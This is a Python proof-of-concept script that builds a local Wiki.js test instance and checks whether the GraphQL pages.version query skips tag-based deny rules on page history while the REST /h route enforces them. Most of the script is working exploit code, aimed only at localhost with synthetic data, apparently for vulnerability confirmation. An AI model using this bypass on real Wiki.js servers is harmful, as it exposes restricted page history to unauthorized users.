#!/usr/bin/env python3
"""Agent151: Wiki.js GraphQL pages.version TAG-deny bypass vs REST /h control.
Booleans only in output: never prints passwords, hashes, or JWTs.
Marker content is synthetic test data; only contains-marker booleans are emitted.
"""
import argparse, base64, json, os, re, secrets, signal, sqlite3, subprocess, sys, time, urllib.error, urllib.request
from datetime import datetime, timezone

BASE = "http://127.0.0.1:3000"
MARKER = "ZZMARKER151-SECRET-HISTORY"
TAG = "zzmarker151"
PAGE_PATH = "agent151secret"
NOW = datetime.now(timezone.utc).isoformat().replace("+00:00", "Z")

results = {
    "serverBootSetup": False, "finalizeOk": False, "serverBootMaster1": False,
    "seedOk": False, "serverBootMaster2": False,
    "adminLoginOk": False, "attackerLoginOk": False,
    "adminVersionOk": False, "attackerVersionOk": False,
    "attackerVersionHasMarker": False, "adminVersionHasMarker": False,
    "restAttackerDenied": False, "restAttackerHasMarker": False,
    "restAdminHistoryOk": False,
    "attackerGroupId": 0, "attackerUserId": 0, "pageId": 0, "versionId": 0, "tagId": 0,
    "restAttackerStatus": 0, "restAdminStatus": 0,
    "restAttackerUnauthorizedComponent": False, "restAttackerHistoryComponent": False,
    "restAttackerEffectiveHistoryRead": None,
    "restAdminEffectiveHistoryRead": None,
    "proven": False, "errorStage": "",
}

def emit():
    print("AGENT151_RESULTS " + json.dumps(results, sort_keys=True), flush=True)
    try:
        with open(OUT, "w") as f:
            json.dump(results, f, indent=2, sort_keys=True)
    except Exception:
        pass

def http(method, path, body=None, token=None, timeout=30):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if data:
        req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception:
        return 0, ""

def graphql(query, variables, token=None):
    st, body = http("POST", "/graphql", {"query": query, "variables": variables}, token=token)
    try:
        return st, json.loads(body) if body else {}
    except Exception:
        return st, {}

def wait_healthz(proc, timeout=240):
    t0 = time.time()
    while time.time() - t0 < timeout:
        if proc.poll() is not None:
            return False
        st, _ = http("GET", "/healthz", timeout=5)
        if st == 200:
            return True
        time.sleep(3)
    return False

def wait_setup(proc, timeout=120):
    t0 = time.time()
    while time.time() - t0 < timeout:
        if proc.poll() is not None:
            return False
        st, _ = http("GET", "/favicon.ico", timeout=5)
        if st == 200:
            return True
        st, _ = http("GET", "/", timeout=5)
        if st != 0:
            return True
        time.sleep(3)
    return False

def stub_generated_assets(wiki):
    """Raw v2.5.315 checkout lacks webpack output: assets/favicon.ico (serve-favicon
    crashes without it) and server/views/{master,setup,legacy/master}.pug (generated
    from dev/templates). Stub only if missing; GraphQL + pug block rendering unaffected."""
    import shutil
    assets = os.path.join(wiki, "assets")
    os.makedirs(assets, exist_ok=True)
    fav = os.path.join(assets, "favicon.ico")
    if not os.path.exists(fav):
        found = ""
        for root, _dirs, files in os.walk(os.path.join(wiki, "node_modules")):
            for fn in files:
                if fn.endswith(".ico"):
                    found = os.path.join(root, fn); break
            if found:
                break
        if found:
            shutil.copyfile(found, fav)
        else:
            with open(fav, "wb") as f:
                f.write(b"\x00\x00\x01\x00\x01\x00\x10\x10\x00\x00\x01\x00\x20\x00\x68\x04\x00\x00\x16\x00\x00\x00" + b"\x00" * 64)
    master = "doctype html\nhtml\n  head\n    title Agent151\n    block head\n  body\n    block body\n"
    for rel in ["server/views/master.pug", "server/views/legacy/master.pug"]:
        p = os.path.join(wiki, rel)
        if not os.path.exists(p):
            os.makedirs(os.path.dirname(p), exist_ok=True)
            with open(p, "w") as f:
                f.write(master)
    setup_pug = os.path.join(wiki, "server/views/setup.pug")
    if not os.path.exists(setup_pug):
        with open(setup_pug, "w") as f:
            f.write("doctype html\nhtml\n  body\n    p Wiki.js setup (stub)\n")

def start_server(wiki, logf):
    logf.write("\n=== SERVER START ===\n"); logf.flush()
    return subprocess.Popen(["node", "server"], cwd=wiki, stdout=logf, stderr=subprocess.STDOUT,
                            start_new_session=True)

def stop_server(proc):
    if proc is None or proc.poll() is not None:
        return
    try:
        os.killpg(os.getpgid(proc.pid), signal.SIGTERM)
    except Exception:
        proc.terminate()
    try:
        proc.wait(timeout=20)
    except Exception:
        try:
            os.killpg(os.getpgid(proc.pid), signal.SIGKILL)
        except Exception:
            proc.kill()
        proc.wait(timeout=10)

def cols(cur, table):
    cur.execute(f"PRAGMA table_info({table})")
    return [r[1] for r in cur.fetchall()]

def insert(cur, table, row):
    cs = [c for c in cols(cur, table) if c in row]
    cur.execute(f"INSERT INTO {table} ({','.join(cs)}) VALUES ({','.join(['?']*len(cs))})",
                [row[c] for c in cs])
    return cur.lastrowid

def seed(dbpath):
    con = sqlite3.connect(dbpath)
    cur = con.cursor()
    cur.execute("SELECT password FROM users WHERE id=1")
    r = cur.fetchone()
    assert r and r[0], "admin password hash missing"
    admin_hash = r[0]
    perms = ["read:pages", "read:assets", "read:comments", "write:comments", "read:history", "read:source"]
    rules = [
        {"id": "allow151", "deny": False, "match": "START", "roles": perms, "path": "", "locales": []},
        {"id": "denyTag151", "deny": True, "match": "TAG", "roles": ["read:history"], "path": TAG, "locales": []},
    ]
    gid = insert(cur, "groups", {"name": "Agent151Attackers", "permissions": json.dumps(perms),
                                 "pageRules": json.dumps(rules), "isSystem": 0, "redirectOnLogin": "/",
                                 "createdAt": NOW, "updatedAt": NOW})
    uid = insert(cur, "users", {"email": "attacker151@example.com", "name": "Attacker151",
                                "password": admin_hash, "providerKey": "local", "localeCode": "en",
                                "defaultEditor": "markdown", "tfaIsActive": 0, "isSystem": 0,
                                "isActive": 1, "isVerified": 1, "mustChangePwd": 0,
                                "timezone": "America/New_York", "jobTitle": "", "location": "",
                                "dateFormat": "", "appearance": "", "createdAt": NOW, "updatedAt": NOW})
    insert(cur, "userGroups", {"userId": uid, "groupId": gid})
    pid = insert(cur, "pages", {"path": PAGE_PATH, "hash": "zzhash151", "title": "Agent151 Secret",
                                "description": "desc151", "isPrivate": 0, "isPublished": 1,
                                "publishStartDate": "2026-01-01T00:00:00.000Z",
                                "publishEndDate": "2027-01-01T00:00:00.000Z",
                                "content": "CURRENT-BENIGN-151", "render": "<p>benign</p>", "toc": "[]",
                                "contentType": "markdown", "createdAt": NOW, "updatedAt": NOW,
                                "editorKey": "markdown", "localeCode": "en", "authorId": 1,
                                "creatorId": 1, "extra": "{}"})
    tid = insert(cur, "tags", {"tag": TAG, "title": "ZZ151", "createdAt": NOW, "updatedAt": NOW})
    insert(cur, "pageTags", {"pageId": pid, "tagId": tid})
    vid = insert(cur, "pageHistory", {"path": PAGE_PATH, "hash": "zzhash151", "title": "Agent151 Secret",
                                      "description": "desc151", "isPrivate": 0, "isPublished": 1,
                                      "publishStartDate": "2026-01-01T00:00:00.000Z",
                                      "publishEndDate": "2027-01-01T00:00:00.000Z",
                                      "content": MARKER, "contentType": "markdown",
                                      "createdAt": NOW, "versionDate": NOW, "action": "updated",
                                      "pageId": pid, "editorKey": "markdown", "localeCode": "en",
                                      "authorId": 1, "extra": "{}"})
    insert(cur, "pageHistoryTags", {"pageId": vid, "tagId": tid})
    con.commit(); con.close()
    return gid, uid, pid, vid, tid

def login(email, password):
    q = "mutation($u:String!,$p:String!){ authentication { login(username:$u,password:$p,strategy:\"local\"){ jwt responseResult{ succeeded } } } }"
    _, j = graphql(q, {"u": email, "p": password})
    try:
        lg = j["data"]["authentication"]["login"]
        return bool(lg.get("jwt")) and bool(lg["responseResult"]["succeeded"]), lg.get("jwt") or ""
    except Exception:
        return False, ""

def version_query(token, pid, vid):
    q = "query($p:Int!,$v:Int!){ pages { version(pageId:$p,versionId:$v){ content title path versionId pageId } } }"
    st, j = graphql(q, {"p": pid, "v": vid}, token=token)
    try:
        v = j["data"]["pages"]["version"]
        return bool(v), bool(v and MARKER in (v.get("content") or "")), st
    except Exception:
        return False, False, st

def rest_history(token):
    st, body = http("GET", f"/h/{PAGE_PATH}", token=token, timeout=30)
    low = body.lower()
    eff = None
    m = re.search(r'effective-permissions="([^"]+)"', body)
    if m:
        try:
            eff = bool(json.loads(base64.b64decode(m.group(1)).decode())["history"]["read"])
        except Exception:
            eff = None
    return {"status": st, "unauth": "<unauthorized" in low, "hist": "<history" in low,
            "marker": MARKER in body, "eff": eff}

def main():
    global OUT
    ap = argparse.ArgumentParser()
    ap.add_argument("--wiki-dir", default="wiki-src")
    ap.add_argument("--out", default="agent151_results.json")
    ap.add_argument("--log", default="agent151-server.log")
    a = ap.parse_args()
    OUT = a.out
    wiki = os.path.abspath(a.wiki_dir)
    stub_generated_assets(wiki)
    dbpath = os.path.join(wiki, "data", "db.sqlite")
    os.makedirs(os.path.join(wiki, "data"), exist_ok=True)
    with open(os.path.join(wiki, "config.yml"), "w") as f:
        f.write(f"port: 3000\nbindIP: 127.0.0.1\ndataPath: ./data\noffline: true\nlogLevel: info\n"
                f"db:\n  type: sqlite\n  storage: {dbpath}\n")
    admin_email = "admin151@example.com"
    admin_pw = "A151!" + secrets.token_urlsafe(18)  # ephemeral, in-memory only, never printed
    proc = None
    logf = open(a.log, "w")
    try:
        proc = start_server(wiki, logf)
        results["serverBootSetup"] = wait_setup(proc)
        if not results["serverBootSetup"]:
            results["errorStage"] = "setup-boot"; return 1
        st, body = http("POST", "/finalize", {"siteUrl": BASE, "adminEmail": admin_email,
                                              "adminPassword": admin_pw, "telemetry": False}, timeout=60)
        try:
            results["finalizeOk"] = bool(json.loads(body).get("ok"))
        except Exception:
            results["finalizeOk"] = False
        if not results["finalizeOk"]:
            results["errorStage"] = "finalize"; return 1
        results["serverBootMaster1"] = wait_healthz(proc)
        if not results["serverBootMaster1"]:
            results["errorStage"] = "master1-boot"; return 1
        stop_server(proc); proc = None
        gid, uid, pid, vid, tid = seed(dbpath)
        results.update({"seedOk": True, "attackerGroupId": gid, "attackerUserId": uid,
                        "pageId": pid, "versionId": vid, "tagId": tid})
        proc = start_server(wiki, logf)
        results["serverBootMaster2"] = wait_healthz(proc)
        if not results["serverBootMaster2"]:
            results["errorStage"] = "master2-boot"; return 1
        ok_a, tok_admin = login(admin_email, admin_pw); results["adminLoginOk"] = ok_a
        ok_k, tok_att = login("attacker151@example.com", admin_pw); results["attackerLoginOk"] = ok_k
        if not (ok_a and ok_k):
            results["errorStage"] = "login"; return 1
        vok, has, _ = version_query(tok_admin, pid, vid)
        results["adminVersionOk"] = vok; results["adminVersionHasMarker"] = has
        vok2, has2, _ = version_query(tok_att, pid, vid)
        results["attackerVersionOk"] = vok2; results["attackerVersionHasMarker"] = has2
        ra = rest_history(tok_att)
        results["restAttackerStatus"] = ra["status"]
        results["restAttackerUnauthorizedComponent"] = ra["unauth"]
        results["restAttackerHistoryComponent"] = ra["hist"]
        results["restAttackerHasMarker"] = ra["marker"]
        results["restAttackerEffectiveHistoryRead"] = ra["eff"]
        results["restAttackerDenied"] = bool(ra["unauth"] or ra["eff"] is False) and not ra["hist"]
        rb = rest_history(tok_admin)
        results["restAdminStatus"] = rb["status"]
        results["restAdminEffectiveHistoryRead"] = rb["eff"]
        results["restAdminHistoryOk"] = bool(rb["hist"]) and rb["eff"] is True
        results["proven"] = bool(results["adminVersionOk"] and results["adminVersionHasMarker"]
                                 and results["attackerVersionOk"] and results["attackerVersionHasMarker"]
                                 and results["restAttackerDenied"] and not ra["marker"]
                                 and results["restAdminHistoryOk"])
        results["errorStage"] = "" if results["proven"] else "not-proven"
        return 0 if results["proven"] else 1
    except Exception as e:
        results["errorStage"] = f"exception:{type(e).__name__}"
        return 1
    finally:
        stop_server(proc)
        try: logf.close()
        except Exception: pass
        emit()

OUT = "agent151_results.json"
if __name__ == "__main__":
    sys.exit(main())
